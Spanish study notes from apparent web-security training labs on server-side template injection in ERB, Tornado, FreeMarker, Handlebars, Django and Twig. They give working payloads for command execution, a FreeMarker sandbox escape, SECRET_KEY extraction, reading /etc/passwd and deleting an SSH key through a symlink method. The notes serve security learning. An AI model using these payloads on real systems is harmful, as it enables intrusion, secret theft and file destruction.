### Aprendizajes en labs

* Cuando el modo de depuración (`debugging`) está habilitado en la aplicación, la identificación y explotación del motor de plantillas resulta considerablemente más directa.

##### Basic server-side template injection
* **Motor de plantillas:** ERB (Ruby).
* El parámetro `message` permitía la inyección de instrucciones interpretables por el motor de plantillas. Este parámetro se reflejaba en la URL al consultar un producto sin stock para renderizar el aviso de disponibilidad.
* Payloads utilizados:

```ruby
<%= 7 * 7 %> # Detección
<%= system('ls -la') %>
<%= system('rm morale.txt') %>
```

##### Basic server-side template injection (code context)
* **Motor de plantillas:** Tornado (Python).
* El vector de inyección fue el parámetro `blog-post-author-display` dentro de una petición POST al modificar el nombre visible en la sección de comentarios. Al renderizarse la sección, la plantilla evaluaba la expresión incrustada en lugar de mostrar texto plano.
* Payloads utilizados:

```python
{{7*7}}
{{ __import__('os').system('ls -la') }}
{{ __import__('os').system('rm morale.txt') }}
```

##### Server-side template injection using documentation
* **Motor de plantillas:** FreeMarker (Java).
* Tras identificar el motor de plantillas subyacente mediante pruebas de error y documentación oficial, se aprovechó la edición directa de la plantilla renderizada para instanciar la clase `Execute` de FreeMarker y ejecutar comandos del sistema.
* Payloads utilizados:

```java
// --<SYSTEM-COMMAND>-- 
${"freemarker.template.utility.Execute"?new()("<SYSTEM-COMMAND>")}
// Ejemplo: ${"freemarker.template.utility.Execute"?new()("rm morale.txt")}
```

##### Server-side template injection in an unknown language with a documented exploit
* **Motor de plantillas:** Handlebars (JavaScript).
* El payload requirió codificación URL (`URL-encoding`) para asegurar que toda la cadena fuera interpretada correctamente por el servidor.
* El vector de entrada fue el parámetro `messages`, expuesto en la URL cuando un producto carecía de stock.
* Payload utilizado:

```javascript
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('<SYSTEM-COMMAND>');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

##### Server-side template injection with information disclosure via user-supplied objects
* **Motor de plantillas:** Django (Python).
* Frameworks como Django utilizan una `SECRET_KEY` (una cadena criptográficamente segura) para firmar datos sensibles como los identificadores de sesión.
* Dado que la aplicación permitía editar la plantilla directamente, fue posible acceder al objeto global `settings` expuesto en el contexto para extraer dicha clave mediante:

```python
{{settings.SECRET_KEY}}
```

##### Server-side template injection in a sandboxed environment
* **Motor de plantillas:** FreeMarker (Java).
* La aplicación permitía editar el contenido de la plantilla dentro de un entorno aislado (`sandbox`).
* Metodología de explotación:
  1. Enumerar las variables válidas disponibles en el contexto del modelo de datos, obteniendo el objeto `product`:

```java
<#list .data_model?keys as key>
${key}
</#list>
// Output: product
```

  2. Utilizar el objeto `product` para acceder al `ClassLoader` de Java y evadir las restricciones del sandbox:

```java
// Reemplazar <OBJECT> por el objeto disponible en el contexto
// <#assign classloader=<OBJECT>.class.protectionDomain.classLoader>
<#assign classloader=product.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

**Análisis del bypass:**

Aunque el sandbox bloqueaba el acceso directo a clases peligrosas para impedir la ejecución remota de código (RCE), no restringía el acceso a los objetos del contexto (`product`) ni a sus propiedades heredadas en Java.

* Se obtiene una referencia al `ClassLoader` encargado de cargar las clases en memoria:

```java
<#assign classloader=product.class.protectionDomain.classLoader>
```

* A través del `ClassLoader`, se carga la clase `ObjectWrapper` de FreeMarker y se obtiene su instancia estándar (`DEFAULT_WRAPPER`):

```java
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
```

* Finalmente, se carga la clase `freemarker.template.utility.Execute`, se instancia mediante `DEFAULT_WRAPPER` y se ejecuta el comando del sistema operativo:

```java
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

##### Server-side template injection with a custom exploit
* **Motor de plantillas:** Twig 2.4.6 (PHP).
* De forma similar al laboratorio *Basic server-side template injection (code context)*, el campo del nombre de usuario en la sección de comentarios evaluaba expresiones de plantilla sin sanitizar. Sin embargo, las restricciones del entorno impedían lograr RCE de forma directa.
* El objetivo consistía en eliminar el archivo `/home/carlos/.ssh/id_rsa`. Al intentar subir un archivo que no fuera una imagen en la funcionalidad de cambio de avatar, la aplicación devolvió un error detallado con rutas internas y trazas de ejecución:

```text
PHP Fatal error:  Uncaught Exception: Uploaded file mime type is not an image: text/plain in /home/carlos/User.php:28
Stack trace:
#0 /home/carlos/avatar_upload.php(19): User->setAvatar('/tmp/alzar_volu...', 'text/plain')
#1 {main}
  thrown in /home/carlos/User.php on line 28
```

Esta divulgación de información reveló la existencia de los archivos `/home/carlos/avatar_upload.php` y `/home/carlos/User.php`, así como el método `setAvatar($filename, $mimetype)` dentro de la clase `User`.

* Aprovechando el contexto SSTI para invocar métodos del objeto `user`, se apuntó el enlace simbólico del avatar hacia archivos arbitrarios del sistema enviando un tipo MIME válido (`image/jpg`) como segundo argumento:

```php
user.setAvatar("/etc/passwd","image/jpg")
```

* Al descargar posteriormente la imagen de avatar desde la aplicación, el servidor devolvía el contenido del archivo enlazado, permitiendo extraer el código fuente de ambos scripts PHP:

```php
// User.php
<?php
class User {
    public $username;
    public $name;
    public $first_name;
    public $nickname;
    public $user_dir;

    public function __construct($username, $name, $first_name, $nickname) {
        $this->username = $username;
        $this->name = $name;
        $this->first_name = $first_name;
        $this->nickname = $nickname;
        $this->user_dir = "users/" . $this->username;
        $this->avatarLink = $this->user_dir . "/avatar";

        if (!file_exists($this->user_dir)) {
            if (!mkdir($this->user_dir, 0755, true))
            {
                throw new Exception("Could not mkdir users/" . $this->username);
            }
        }
    }

    public function setAvatar($filename, $mimetype) {
        if (strpos($mimetype, "image/") !== 0) {
            throw new Exception("Uploaded file mime type is not an image: " . $mimetype);
        }

        if (is_link($this->avatarLink)) {
            $this->rm($this->avatarLink);
        }

        if (!symlink($filename, $this->avatarLink)) {
            throw new Exception("Failed to write symlink " . $filename . " -> " . $this->avatarLink);
        }
    }

    public function delete() {
        $file = $this->user_dir . "/disabled";
        if (file_put_contents($file, "") === false) {
            throw new Exception("Could not write to " . $file);
        }
    }

    public function gdprDelete() {
        $this->rm(readlink($this->avatarLink));
        $this->rm($this->avatarLink);
        $this->delete();
    }

    private function rm($filename) {
        if (!unlink($filename)) {
            throw new Exception("Could not delete " . $filename);
        }
    }
}
?>
```

```php
// avatar_upload.php
<?php
require_once("./User.php");

if ($_FILES['avatar']['error'] !== 0) {
    throw new Exception("Error in file upload: " . $_FILES['avatar']['error']);
}

if (strpos($_FILES['avatar']['name'], "/") !== false || strpos($_FILES['avatar']['name'], ".") === false) {
    throw new Exception("Uploaded file name is invalid: " . $_FILES['avatar']['name']);
}

$file = "/tmp/" . $_FILES['avatar']['name'];
if (!move_uploaded_file($_FILES['avatar']['tmp_name'], $file)) {
    throw new Exception("Could not move uploaded file '" . $_FILES['avatar']['tmp_name'] . "' to '" . $file . "'");
}

$user = new User($_POST['user'], null, null, null);
$user->setAvatar($file, $_FILES['avatar']['type']);
header('Location: ./');
?>
```

* El análisis del código reveló que el método `gdprDelete()` ejecuta `unlink()` sobre el destino al que apunta el enlace simbólico `avatarLink` (`readlink($this->avatarLink)`). Para completar la explotación:
  1. Se estableció un enlace simbólico apuntando a `/home/carlos/.ssh/id_rsa` mediante `setAvatar()`.
  2. Se invocó `gdprDelete()` para eliminar el archivo objetivo.

```php
// 1. Asignar el archivo objetivo al enlace simbólico avatarLink
user.setAvatar("/home/carlos/.ssh/id_rsa", "image/jpg")
// 2. Invocar gdprDelete para eliminar el destino del enlace simbólico
user.gdprDelete()
```